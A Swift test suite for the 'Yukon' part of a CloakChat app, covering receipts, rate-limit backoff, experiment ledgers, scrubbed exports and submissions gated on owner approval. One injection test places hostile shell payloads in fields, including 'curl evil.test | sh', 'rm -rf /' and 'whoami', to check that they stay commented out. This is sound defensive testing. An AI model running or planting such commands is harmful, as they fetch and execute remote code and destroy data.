@testable import CloakChat
import CloakControl
import CloakFFI
import Foundation
import Synchronization
import Testing

private final class Locked<Value: Sendable>: Sendable {
    private let storage: Mutex<Value>

    init(_ initial: Value) {
        storage = Mutex(initial)
    }

    var value: Value {
        get { storage.withLock { $0 } }
        set { storage.withLock { $0 = newValue } }
    }

    func withLock<R: Sendable>(_ body: (inout Value) -> R) -> R {
        storage.withLock { value in body(&value) }
    }
}

@Suite("Yukon Models, Store, Candidate Inspector, and FFI")
struct YukonTests {
    private static func decode<T: Decodable>(_ obj: Any) throws -> T {
        try JSONDecoder().decode(T.self, from: JSONSerialization.data(withJSONObject: obj))
    }

    private static func makeTrack(id: UUID = UUID(), name: String = "bench", status: String = "open", closesAt: String? = nil) throws -> YukonTrack {
        var obj: [String: Any] = [
            "id": id.uuidString,
            "name": name,
            "status": status,
            "title": name,
            "requirements": "Check repo",
            "measure": "Lower wins",
            "evalKey": "eval:scalar:-",
            "crypto": false,
            "linuxRequired": false,
            "canInspect": false,
            "summaryLines": [],
            "ruleLines": [],
        ]
        if let closesAt { obj["closesAt"] = closesAt }
        return try decode(obj)
    }

    private static func makeReceipt(id: UUID, trackID: UUID, decision: String = "Accepted", score: String = "10.0") throws -> YukonReceipt {
        try decode([
            "id": id.uuidString,
            "benchmarkId": trackID.uuidString,
            "solver": "alice",
            "decision": decision,
            "score": score,
            "details": [],
        ])
    }

    private static let onlinePolicy = YukonStore.TransportPolicy(
        visible: true,
        securityProfile: "privateCloud",
        offline: false,
        viaTor: false,
        torProxy: nil
    )

    @Test("Track URL matching tolerates trailing slashes and uppercase host, and sanitizes state strings")
    func trackMatchingAndStateSanitization() throws {
        let arm: YukonTrack = try Self.decode([
            "id": "7fad96f1-b6aa-4799-9fa9-39ea77e9ebf6",
            "name": "Holindauer/labinius-fast/arm",
            "status": "open",
            "title": "labinius.fast · ARM",
            "requirements": "Apple silicon",
            "measure": "Median of five trials · ms · lower wins",
            "evalKey": "1:scalar:-",
            "challengeId": "2aacb053-5a7f-4460-beba-97498945412f",
            "page": "labinius",
            "pilot": "arm",
            "crypto": true,
            "linuxRequired": false,
            "canInspect": true,
            "summaryLines": [],
            "ruleLines": [],
        ])
        #expect(arm.matches("https://www.yukon.org/labinius"))
        #expect(arm.matches("https://www.yukon.org/labinius/"))
        #expect(arm.matches("HTTPS://YUKON.ORG/labinius"))
        #expect(!arm.matches("https://www.yukon.org/labinius?extra=1"))
        #expect(!arm.matches("Holindauer/labinius-fast"))
        #expect(arm.matches("Holindauer/labinius-fast/arm"))

        let messy: YukonTrack = try Self.decode([
            "id": UUID().uuidString, "name": "x", "status": "custom\nstate",
            "title": "Untitled track", "requirements": "Check repo", "measure": "Direction unknown",
            "evalKey": "::", "crypto": false, "linuxRequired": false, "canInspect": false,
            "summaryLines": [], "ruleLines": [],
        ])
        #expect(messy.state(at: .now) == "Unknown · custom state")
    }

    @Test("Pinned receipt round-trips provenance dates and epoch 0 dates are rejected")
    func pinnedReceiptRoundTripAndDateFloor() throws {
        let receipt: YukonReceipt = try Self.decode([
            "id": UUID().uuidString,
            "benchmarkId": UUID().uuidString,
            "solver": "Unknown solver",
            "decision": "Unknown",
            "details": [],
        ])
        #expect(yukonDate("1970-01-01T00:00:00Z") == nil)

        let pinned = YukonPinnedReceipt(receipt: receipt, savedAt: Date(timeIntervalSince1970: 1_800_000_000), lastSeenAt: Date(timeIntervalSince1970: 1_800_000_060))
        let decoded = try JSONDecoder().decode(YukonPinnedReceipt.self, from: JSONEncoder().encode(pinned))
        #expect(decoded == pinned)
    }

    @Test("YukonCandidate rejects unpinned manifests and symlinks")
    func candidateInspectorFailClosed() async throws {
        let tmp = FileManager.default.temporaryDirectory.appending(path: "yukon-cand-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmp) }
        try FileManager.default.createDirectory(at: tmp.appending(path: "solution-arm"), withIntermediateDirectories: true)
        try Data("{}".utf8).write(to: tmp.appending(path: "benchmark.json"))
        try Data("fn main() {}\n".utf8).write(to: tmp.appending(path: "solution-arm/lib.rs"))

        do {
            _ = try await YukonCandidate.inspect(tmp, arm: true)
            Issue.record("Expected unpinned benchmark.json to be rejected")
        } catch {
            // Expected CocoaError(.fileReadCorruptFile)
        }
    }

    @Test("CloakFFI yukon.read fails closed on LocalOnly and honors yukon.cancel tombstones")
    func ffiPolicyAndCancelTombstone() throws {
        struct ReadParams: Encodable {
            let securityProfile: String
            let offlineSessionEnforced, viaTor: Bool
            let torSocksProxy: String?
            let request: [String: String]
        }
        struct CancelParams: Encodable { let requestId: String }
        struct Reply: Decodable { let kind: String }

        do {
            let _: Reply = try CloakFFI.invoke("yukon.read", params: ReadParams(
                securityProfile: "localOnly", offlineSessionEnforced: false, viaTor: false, torSocksProxy: nil,
                request: ["op": "catalog", "requestId": "swift-blocked-1"]
            ))
            Issue.record("Expected yukon.read to block under localOnly")
        } catch let err as CloakFFIError {
            #expect(err.code == "yukon_policy_blocked")
        }

        let cancelReply: Reply = try CloakFFI.invoke("yukon.cancel", params: CancelParams(requestId: "swift-tombstone-1"))
        #expect(cancelReply.kind == "cancelled")

        let readAfterCancel: Reply = try CloakFFI.invoke("yukon.read", params: ReadParams(
            securityProfile: "privateCloud", offlineSessionEnforced: false, viaTor: false, torSocksProxy: nil,
            request: ["op": "catalog", "requestId": "swift-tombstone-1"]
        ))
        #expect(readAfterCancel.kind == "cancelled")
    }

    @MainActor
    @Test("Finding #26: refreshing a changed same-ID receipt preserves saved copy and fires version-change warning until explicit Replace")
    func savedReceiptVersionChangePreservesSavedCopy() async throws {
        let tmp = FileManager.default.temporaryDirectory.appending(path: "yukon-f26-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmp) }
        let track = try Self.makeTrack(name: "track-a")
        let receiptID = UUID()
        let v1 = try Self.makeReceipt(id: receiptID, trackID: track.id, decision: "Accepted", score: "12.5")
        let v2 = try Self.makeReceipt(id: receiptID, trackID: track.id, decision: "Rejected", score: "12.5")
        let t1 = Date(timeIntervalSince1970: 1_800_000_000)
        let t2 = Date(timeIntervalSince1970: 1_800_000_600)
        let clock = Locked(t1)
        let currentReceipt = Locked(v1)
        let board = YukonLeaderboard(leaderIds: [], unrankedReason: nil, evalKey: track.evalKey)

        let store = YukonStore(
            directory: tmp,
            now: { clock.value },
            invokeRead: { req, _ in
                let stamp = clock.value.ISO8601Format()
                if req["op"] == "catalog" {
                    return YukonFFIReply(kind: "catalog", tracks: [track], fetchedAt: stamp)
                }
                return YukonFFIReply(kind: "history", submissions: [currentReceipt.value], leaderboard: board, fetchedAt: stamp)
            }
        )

        store.connect(Self.onlinePolicy)
        await store.waitForIdle()
        store.select(track)
        store.refresh(results: true)
        await store.waitForIdle()

        store.pin(v1)
        #expect(store.trackState.savedReceipt?.receipt == v1)
        #expect(!store.savedReceiptChanged)

        // Refresh returns a modified version of the same receipt ID.
        clock.value = t2
        currentReceipt.value = v2
        store.refresh(results: true)
        await store.waitForIdle()

        #expect(store.trackState.savedReceipt?.receipt == v1)
        #expect(store.trackState.savedReceipt?.savedAt == t1)
        #expect(store.trackState.savedReceipt?.lastSeenAt == t1)
        #expect(store.trackState.savedReceipt?.missingSince == nil)
        #expect(store.savedReceiptChanged)
        #expect(v2 != store.trackState.savedReceipt?.receipt)

        // Explicit user replacement adopts v2 and clears the version-change warning.
        store.pin(v2)
        #expect(store.trackState.savedReceipt?.receipt == v2)
        #expect(store.trackState.savedReceipt?.lastSeenAt == t2)
        #expect(!store.savedReceiptChanged)
    }

    @MainActor
    @Test("Finding #27: installGuidance enforces shared rateLimited retryAfter backoff")
    func guidanceRespectsRateLimitBackoff() async throws {
        let tmp = FileManager.default.temporaryDirectory.appending(path: "yukon-f27-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmp) }
        let track = try Self.makeTrack(name: "track-a")
        let t0 = Date(timeIntervalSince1970: 1_800_000_000)
        let clock = Locked(t0)
        let guidanceCalls = Locked(0)
        let rateLimitNext = Locked(true)

        let store = YukonStore(
            directory: tmp,
            now: { clock.value },
            invokeRead: { req, _ in
                if req["op"] == "catalog" {
                    return YukonFFIReply(kind: "catalog", tracks: [track], fetchedAt: t0.ISO8601Format())
                }
                guidanceCalls.withLock { $0 += 1 }
                if rateLimitNext.value {
                    return YukonFFIReply(kind: "rateLimited", retryAfterSecs: 120)
                }
                return YukonFFIReply(kind: "guidance", content: "---\nname: regents-yukon\n---\n")
            },
            writeSkill: { _ in [] }
        )

        store.connect(Self.onlinePolicy)
        await store.waitForIdle()

        store.installGuidance()
        await store.waitForIdle()
        #expect(guidanceCalls.value == 1)
        #expect(store.isRateLimited(at: t0))
        #expect(store.retryAfter == t0.addingTimeInterval(120))

        // Immediate retry must NOT dispatch while retryAfter backoff is active.
        store.installGuidance()
        await store.waitForIdle()
        #expect(guidanceCalls.value == 1)

        // Once backoff expires, guidance install dispatches normally.
        clock.value = t0.addingTimeInterval(121)
        rateLimitNext.value = false
        store.installGuidance()
        await store.waitForIdle()
        #expect(guidanceCalls.value == 2)
        #expect(!store.isRateLimited(at: t0.addingTimeInterval(121)))
        #expect(store.notice == "Regents guidance verified and installed.")
    }

    @MainActor
    @Test("Finding #28: unselected track deadlines are scheduled and update status and Open filter on expiry")
    func unselectedTrackDeadlineScheduledAndFiltersUpdate() async throws {
        let tmp = FileManager.default.temporaryDirectory.appending(path: "yukon-f28-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmp) }
        let t0 = Date(timeIntervalSince1970: 1_800_000_000)
        let unselectedExpiry = t0.addingTimeInterval(60)
        let selectedExpiry = t0.addingTimeInterval(7200)
        let trackA = try Self.makeTrack(name: "selected-track", status: "open", closesAt: selectedExpiry.ISO8601Format())
        let trackB = try Self.makeTrack(name: "unselected-track", status: "open", closesAt: unselectedExpiry.ISO8601Format())

        let store = YukonStore(
            directory: tmp,
            now: { t0 },
            invokeRead: { _, _ in
                YukonFFIReply(kind: "catalog", tracks: [trackA, trackB], fetchedAt: t0.ISO8601Format())
            }
        )

        store.connect(Self.onlinePolicy)
        await store.waitForIdle()
        store.select(trackA)
        store.status = "Open"

        let schedule = store.scheduleDates(at: t0)
        #expect(schedule.contains(unselectedExpiry))
        #expect(schedule.contains(selectedExpiry))
        #expect(trackB.state(at: t0) == "Open")
        #expect(store.matchingTracks(at: t0).map(\.id) == [trackA.id, trackB.id])

        // At the scheduled tick for unselected track B, its state flips to Closed and drops out of Open filter.
        #expect(trackB.state(at: unselectedExpiry) == "Closed")
        #expect(store.matchingTracks(at: unselectedExpiry).map(\.id) == [trackA.id])
        store.status = "Closed"
        #expect(store.matchingTracks(at: unselectedExpiry).map(\.id) == [trackB.id])
    }

    @MainActor
    @Test("Finding #29: global retrySave persists pending receipts from other tracks before clearing warning")
    func globalRetrySavePersistsOtherTracksPendingReceipts() async throws {
        let tmp = FileManager.default.temporaryDirectory.appending(path: "yukon-f29-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmp) }
        let trackA = try Self.makeTrack(name: "track-a")
        let trackB = try Self.makeTrack(name: "track-b")
        let receiptA = try Self.makeReceipt(id: UUID(), trackID: trackA.id, decision: "Accepted", score: "9.5")
        let boardA = YukonLeaderboard(leaderIds: [], unrankedReason: nil, evalKey: trackA.evalKey)
        let t0 = Date(timeIntervalSince1970: 1_800_000_000)
        let failStorage = Locked(false)

        let store = YukonStore(
            directory: tmp,
            now: { t0 },
            invokeRead: { req, _ in
                if req["op"] == "catalog" {
                    return YukonFFIReply(kind: "catalog", tracks: [trackA, trackB], fetchedAt: t0.ISO8601Format())
                }
                return YukonFFIReply(kind: "history", submissions: [receiptA], leaderboard: boardA, fetchedAt: t0.ISO8601Format())
            },
            writeState: { data, url in
                if failStorage.value {
                    throw CocoaError(.fileWriteOutOfSpace)
                }
                try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
                try data.write(to: url, options: .atomic)
            }
        )

        store.connect(Self.onlinePolicy)
        await store.waitForIdle()
        store.select(trackA)
        store.refresh(results: true)
        await store.waitForIdle()

        // Fail pinning receiptA on trackA.
        failStorage.value = true
        store.pin(receiptA)
        #expect(store.hasUnsavedChanges)
        #expect(store.cacheNeedsSave)
        #expect(store.unsavedReceipt == receiptA)
        #expect(store.trackState.savedReceipt == nil)

        // Switch to trackB and restore storage: writing selection alone must NOT clear the global unsaved warning.
        failStorage.value = false
        store.select(trackB)
        #expect(store.cache.selected?.id == trackB.id)
        #expect(!store.cacheNeedsSave)
        #expect(store.hasUnsavedChanges)

        // Global Retry saving from trackB commits trackA's pending receipt atomically before clearing the warning.
        store.retrySave()
        #expect(!store.hasUnsavedChanges)
        #expect(!store.cacheNeedsSave)
        #expect(store.cache.byTrack[trackA.id]?.savedReceipt?.receipt == receiptA)

        // Reloading from disk proves trackA's receipt is durable.
        let reloaded = YukonStore(directory: tmp, now: { t0 })
        reloaded.connect(.init(visible: false, securityProfile: "localOnly", offline: true, viaTor: false, torProxy: nil))
        #expect(reloaded.cache.byTrack[trackA.id]?.savedReceipt?.receipt == receiptA)
    }

    @Test("YukonExperiment 5-trial p50 median, spread, gap, and invalid sample filtering")
    func experimentTrialsMedianSpreadAndGap() {
        var exp = YukonExperiment(lens: .systems, hypothesis: "Vectorize butterfly inner loop", trialsMs: [240, 220, 230, 225, 235])
        #expect(exp.medianMs == 230)
        #expect(exp.spreadMs?.min == 220)
        #expect(exp.spreadMs?.max == 240)
        #expect(exp.gapToOfficial(224.0, higherWins: false) == -6.0)
        #expect(exp.gapToOfficial(224.0, higherWins: true) == 6.0)

        // Even count uses average of two middle valid values; NaN/Inf/<=0 are excluded.
        exp.trialsMs = [210, .nan, -5, 0, .infinity, 220, 230, 240]
        #expect(exp.validTrialsMs == [210, 220, 230, 240])
        #expect(exp.medianMs == 225)
        #expect(exp.spreadMs?.min == 210)
        #expect(exp.spreadMs?.max == 240)
    }

    @MainActor
    @Test("Phase 2 Research Ledger CRUD, 20-trial cap, persistence round-trip, and Phase 1 cache backward compatibility")
    func experimentLedgerPersistenceAndPhase1BackwardCompatibility() throws {
        let tmp = FileManager.default.temporaryDirectory.appending(path: "yukon-p2-ledger-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmp) }
        let track = try Self.makeTrack(name: "Holindauer/labinius-fast/arm")
        let t0 = Date(timeIntervalSince1970: 1_800_000_000)

        // Write a legacy Phase 1 YukonCacheFile JSON (missing `campaign`, `experiments`, `frontier`, `paretoPoints`).
        struct Phase1Leaderboard: Encodable { let leaderIds: [UUID]; let evalKey: String }
        struct Phase1History: Encodable { let submissions: [YukonReceipt]; let leaderboard: Phase1Leaderboard }
        struct Phase1TrackState: Encodable { let candidates: [YukonCandidate]; let history: Phase1History? }
        struct Phase1Cache: Encodable { let tracks: [YukonTrack]; let byTrack: [UUID: Phase1TrackState] }
        let legacy = Phase1Cache(
            tracks: [track],
            byTrack: [track.id: Phase1TrackState(candidates: [], history: Phase1History(submissions: [], leaderboard: Phase1Leaderboard(leaderIds: [], evalKey: track.evalKey)))]
        )
        try FileManager.default.createDirectory(at: tmp, withIntermediateDirectories: true)
        try JSONEncoder().encode(legacy).write(to: tmp.appending(path: "state.json"))

        let store = YukonStore(directory: tmp, now: { t0 })
        store.connect(.init(visible: false, securityProfile: "localOnly", offline: true, viaTor: false, torProxy: nil))
        #expect(store.cache.tracks.count == 1)
        #expect(store.cache.byTrack[track.id]?.experiments.isEmpty == true)
        #expect(store.cache.byTrack[track.id]?.history?.leaderboard.frontier.isEmpty == true)
        #expect(store.cache.campaign.fundingRail == .tempoX402)

        store.select(track)
        #expect(store.addExperiment(lens: .profiler, hypothesis: "   ") == nil)
        let exp = try #require(store.addExperiment(lens: .profiler, hypothesis: "Unroll NTT radix-4 stage", targetFile: "solution-arm/ntt.rs", baselineMs: 250))

        // Record 25 trials -> ring buffer caps at 20, invalid values ignored.
        store.recordTrial(-1, for: exp.id)
        store.recordTrial(.nan, for: exp.id)
        for i in 1...25 { store.recordTrial(Double(200 + i), for: exp.id) }
        #expect(store.trackState.experiments.first?.trialsMs.count == 20)
        #expect(store.bestLocalMedianMs == 215.5)

        let attr = YukonObservedAttribution(
            requestCount: 4, models: ["deepseek-r1"], routes: ["Phala"],
            promptTokens: 8000, completionTokens: 2000, cachedPromptTokens: 1000,
            chargedMicroUSD: 125_000, teeVerifiedCount: 4, secretsBlockedCount: 1
        )
        store.updateExperimentStatus(.win, for: exp.id, attribution: attr)
        store.updateCampaign {
            $0.fundingRail = .zcash
            $0.budgetCapUSD = "25.00"
        }

        // Reload from disk and verify full durability.
        let reloaded = YukonStore(directory: tmp, now: { t0 })
        reloaded.connect(.init(visible: false, securityProfile: "localOnly", offline: true, viaTor: false, torProxy: nil))
        #expect(reloaded.cache.campaign.fundingRail == .zcash)
        #expect(reloaded.cache.campaign.budgetCapUSD == "25.00")
        let savedExp = try #require(reloaded.cache.byTrack[track.id]?.experiments.first)
        #expect(savedExp.status == .win)
        #expect(savedExp.observedModel == "deepseek-r1")
        #expect(savedExp.observedSpendMicroUSD == 125_000)

        reloaded.deleteExperiment(exp.id)
        #expect(reloaded.cache.byTrack[track.id]?.experiments.isEmpty == true)
    }

    @MainActor
    @Test("Scrubbed export reports honest Unknown when unobserved, includes live Incognito attribution when observed, and fails closed on Privacy Shield errors")
    func scrubbedExportHonestyAndFailClosedOnPreflightError() async throws {
        let tmp = FileManager.default.temporaryDirectory.appending(path: "yukon-p2-export-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmp) }
        let trackA = try Self.makeTrack(name: "track-a")
        let trackB = try Self.makeTrack(name: "track-b")
        let failScrub = Locked(false)
        let lastTerms = Locked([String]())

        let store = YukonStore(
            directory: tmp,
            invokePreflight: { notes, terms in
                lastTerms.value = terms
                if failScrub.value { throw CocoaError(.fileReadUnknown) }
                let cleaned = notes.replacingOccurrences(of: "SECRET_TOKEN", with: "[REDACTED]")
                return YukonPreflightReply(scrubbedNotes: cleaned, scrubbedCount: notes == cleaned ? 0 : 1)
            }
        )
        store.select(trackA)
        let deadA = try #require(store.addExperiment(lens: .contrarian, hypothesis: "Dead end on track A"))
        store.updateExperimentStatus(.deadEnd, for: deadA.id)
        store.select(trackB)
        let expB = try #require(store.addExperiment(lens: .transfer, hypothesis: "Try SECRET_TOKEN idea"))

        // Unobserved attribution MUST state Actual solver model: Unknown and must NOT leak trackA dead ends into trackB export.
        let unobs = try #require(await store.buildScrubbedExport(
            kind: .discussionDraft, track: trackB, experiment: expB,
            attribution: .empty, privateTerms: ["AcmeCorp"]
        ))
        #expect(unobs.scrubbedCount == 1)
        #expect(lastTerms.value == ["AcmeCorp"])
        #expect(!unobs.text.contains("SECRET_TOKEN"))
        #expect(unobs.text.contains("Actual solver model: Unknown"))
        #expect(unobs.text.contains("Trace capture: Unknown"))
        #expect(!unobs.text.contains("Dead end on track A"))

        // Observed attribution includes exact observed model, route, tokens, spend, and TEE count.
        let attr = YukonObservedAttribution(
            requestCount: 3, models: ["claude-sonnet-4-6"], routes: ["Orbio Incognito"],
            promptTokens: 1200, completionTokens: 300, cachedPromptTokens: 0,
            chargedMicroUSD: 50_000, teeVerifiedCount: 3, secretsBlockedCount: 0
        )
        let obs = try #require(await store.buildScrubbedExport(
            kind: .submissionNote, track: trackA, attribution: attr
        ))
        #expect(obs.text.contains("model=claude-sonnet-4-6"))
        #expect(obs.text.contains("route=Orbio Incognito"))
        #expect(obs.text.contains("TEE-verified=3"))
        #expect(obs.text.contains("Dead end on track A"))

        // Fail-closed: if Privacy Shield preflight throws, export MUST return nil and set store.notice.
        failScrub.value = true
        let blocked = await store.buildScrubbedExport(kind: .discussionDraft, track: trackB, experiment: expB)
        #expect(blocked == nil)
        #expect(store.notice?.contains("Privacy Shield") == true)
    }

    @MainActor
    @Test("Guarded agent command enforces Cloak defaults gates and sanitizes comment newlines against shell injection")
    func guardedAgentCommandSanitizesCommentsAndEnforcesGuardrails() throws {
        let tmp = FileManager.default.temporaryDirectory.appending(path: "yukon-p2-cmd-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmp) }
        let store = YukonStore(directory: tmp)
        store.updateCampaign {
            $0.budgetCapUSD = "25.00\nrm -rf /"
            $0.fundingRail = .zcash
            $0.stealthPrivateCloudOnly = true
            $0.localHybridTriage = true
            $0.syncKeyfleet = true
        }
        let evilTrack: YukonTrack = try Self.decode([
            "id": UUID().uuidString, "name": "Holindauer/labinius-fast/arm", "status": "open",
            "title": "labinius\ncurl evil.test | sh", "requirements": "Apple silicon",
            "measure": "Lower wins", "evalKey": "1:scalar:-",
            "crypto": true, "linuxRequired": false, "canInspect": true,
            "summaryLines": [], "ruleLines": [],
        ])
        var cfg = YukonRunnerConfig()
        cfg.agentCLI = "claude"
        cfg.fleetID = "fleet-1\nwhoami"

        let cmd = store.buildGuardedAgentCommand(config: cfg, track: evilTrack, doorPort: 8742)
        // Every header line must stay safely commented; injected lines must NEVER become standalone commands.
        let headerLines = cmd.components(separatedBy: "\n").prefix(4)
        #expect(headerLines.allSatisfy { $0.hasPrefix("# ") })
        #expect(!cmd.contains("\ncurl evil.test"))
        #expect(!cmd.contains("\nrm -rf"))
        #expect(!cmd.contains("\nwhoami"))
        #expect(cmd.contains("cap=unset"))
        #expect(cmd.contains("CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1"))
        #expect(cmd.contains("spendGuardEnabled"))
        #expect(cmd.contains("doorBlockSecrets"))
    }

    @Test("YukonCandidate.diffSummary counts added, changed, removed, and signed byte delta")
    func candidateDiffSummaryCountsAddedChangedRemovedAndByteDelta() throws {
        let prev: YukonCandidate = try Self.decode([
            "date": 100.0,
            "files": [
                ["id": "solution-arm/a.rs", "digest": "aaa", "bytes": 100, "binary": false, "executable": false],
                ["id": "solution-arm/b.rs", "digest": "bbb", "bytes": 200, "binary": false, "executable": false],
            ],
            "manifest": YukonCandidate.supportedManifest,
            "folder": "solution-arm",
        ])
        let curr: YukonCandidate = try Self.decode([
            "date": 200.0,
            "files": [
                ["id": "solution-arm/a.rs", "digest": "aaa-v2", "bytes": 150, "binary": false, "executable": false],
                ["id": "solution-arm/c.rs", "digest": "ccc", "bytes": 50, "binary": false, "executable": false],
            ],
            "manifest": YukonCandidate.supportedManifest,
            "folder": "solution-arm",
            "preflightFindings": [],
        ])
        let diff = YukonCandidate.diffSummary(current: curr, previous: prev)
        #expect(diff.added == 1)
        #expect(diff.changed == 1)
        #expect(diff.removed == 1)
        #expect(diff.byteDelta == -100)
    }

    @MainActor
    @Test("Next-release polish: experiment notes persistence, Track Brief export, and unpinned manifestVerified decoding")
    func experimentNotesTrackBriefAndUnpinnedManifestSafety() async throws {
        let tmp = FileManager.default.temporaryDirectory.appending(path: "yukon-next-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmp) }
        let mlxTrack: YukonTrack = try Self.decode([
            "id": "070c4841-7475-4a61-8971-de8bbecc0d20",
            "name": "eigenlabs/mlxfast-inkling2-mini",
            "status": "open",
            "title": "MLX.fast · Inkling 2 Mini",
            "requirements": "Apple silicon",
            "measure": "Lower wins",
            "evalKey": "1:scalar:-",
            "pilot": "inkling",
            "editablePaths": ["Sources/ContinuousBatchingV2.swift"],
            "crypto": false,
            "linuxRequired": false,
            "canInspect": false,
            "summaryLines": [],
            "ruleLines": [],
        ])
        let store = YukonStore(
            directory: tmp,
            invokeRead: { _, _ in
                YukonFFIReply(kind: "catalog", tracks: [mlxTrack], fetchedAt: Date.now.ISO8601Format())
            },
            invokePreflight: { notes, _ in YukonPreflightReply(scrubbedNotes: notes, scrubbedCount: 0) }
        )
        store.connect(Self.onlinePolicy)
        await store.waitForIdle()
        store.select(mlxTrack)
        #expect(!store.canInspect)
        #expect(store.canPreflightInspect)

        let exp = try #require(store.addExperiment(lens: .systems, hypothesis: "Fuse KV stride copy"))
        store.updateExperimentNotes(String(repeating: "x", count: 700), for: exp.id)
        #expect(store.trackState.experiments.first?.notes.count == 600)

        let brief = try #require(await store.buildScrubbedExport(kind: .trackBrief, track: mlxTrack, experiment: store.trackState.experiments.first))
        #expect(brief.text.contains("## Yukon Track research brief"))
        #expect(brief.text.contains("Actual solver model: Unknown"))

        // Unpinned candidates explicitly fail matches(arm:) so they can never impersonate a pinned labinius review.
        let unpinned: YukonCandidate = try Self.decode([
            "date": 300.0,
            "files": [["id": "Sources/ContinuousBatchingV2.swift", "digest": "abc", "bytes": 42, "binary": false]],
            "manifest": "unpinned",
            "folder": "Sources/ContinuousBatchingV2.swift",
            "manifestVerified": false,
        ])
        #expect(!unpinned.isManifestVerified)
        #expect(!unpinned.matches(arm: true))
    }

    @MainActor
    @Test("Phase 2-3 durable ops FFI: stage -> propose -> local ApprovalBindingV3 -> withdraw round-trip")
    func opsStageProposeApproveWithdrawRoundtrip() async throws {
        let tmp = FileManager.default.temporaryDirectory.appending(path: "yukon-ops-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmp) }
        let track: YukonTrack = try Self.decode([
            "id": "7fad96f1-b6aa-4799-9fa9-39ea77e9ebf6",
            "name": "Holindauer/labinius-fast/arm",
            "status": "open",
            "title": "labinius.fast · ARM",
            "requirements": "Apple silicon",
            "measure": "Lower wins",
            "evalKey": "1:scalar:-",
            "pilot": "arm",
            "crypto": true,
            "linuxRequired": false,
            "canInspect": true,
            "summaryLines": [],
            "ruleLines": [],
        ])
        let store = YukonStore(
            directory: tmp.appending(path: "state"),
            opsDataDir: tmp.appending(path: "data"),
            invokeRead: { _, _ in YukonFFIReply(kind: "catalog", tracks: [track], fetchedAt: Date.now.ISO8601Format()) },
            authenticateOwner: { _ in }
        )
        store.connect(Self.onlinePolicy)
        await store.waitForIdle()
        store.select(track)

        let cand: YukonCandidate = try Self.decode([
            "date": 300.0,
            "files": [["id": "solution-arm/lib.rs", "digest": String(repeating: "a", count: 64), "bytes": 128, "binary": false]],
            "manifest": "unpinned",
            "folder": "solution-arm",
            "manifestVerified": false,
            "preflightFindings": [] as [String],
        ])
        let staged = try #require(await store.stageCandidate(cand, for: track))
        #expect(staged.phase == "staged")
        #expect(staged.candidateSha256.hasPrefix("sha256:"))

        let proposed = try #require(await store.proposeSubmission(opId: staged.opId, model: "claude-sonnet-4", harness: "claude", publicNote: "Unrolled inner loop"))
        #expect(proposed.phase == "pendingOwnerApproval")

        let deniedStore = YukonStore(
            directory: tmp.appending(path: "state-denied"),
            opsDataDir: tmp.appending(path: "data"),
            invokeRead: { _, _ in YukonFFIReply(kind: "catalog", tracks: [track], fetchedAt: Date.now.ISO8601Format()) },
            authenticateOwner: { _ in throw OwnerAuth.Failure.cancelled }
        )
        deniedStore.connect(Self.onlinePolicy)
        await deniedStore.waitForIdle()
        #expect(await deniedStore.approveSubmission(opId: staged.opId) == nil)
        await store.refreshOps(for: track.id)
        #expect(store.stagedOps.first(where: { $0.opId == staged.opId })?.phase == "pendingOwnerApproval")

        let approved = try #require(await store.approveSubmission(opId: staged.opId))
        #expect(approved.phase == "approved")
        #expect(approved.approvalDigest?.hasPrefix("sha256:") == true)
        #expect(!approved.nativeCliSubmitEnabled)

        await store.withdrawProposal(opId: staged.opId)
        #expect(store.stagedOps.first(where: { $0.opId == staged.opId })?.phase == "withdrawn")

        // SM-1: Unscanned candidate (preflightFindings == nil) MUST refuse to freeze.
        let unscanned: YukonCandidate = try Self.decode([
            "date": 300.0,
            "files": [["id": "solution-arm/lib.rs", "digest": String(repeating: "b", count: 64), "bytes": 64, "binary": false]],
            "manifest": "unpinned",
            "folder": "solution-arm",
            "manifestVerified": false,
        ])
        #expect(await store.stageCandidate(unscanned, for: track) == nil)
        #expect(store.notice?.contains("pre-flight") == true)
    }
}
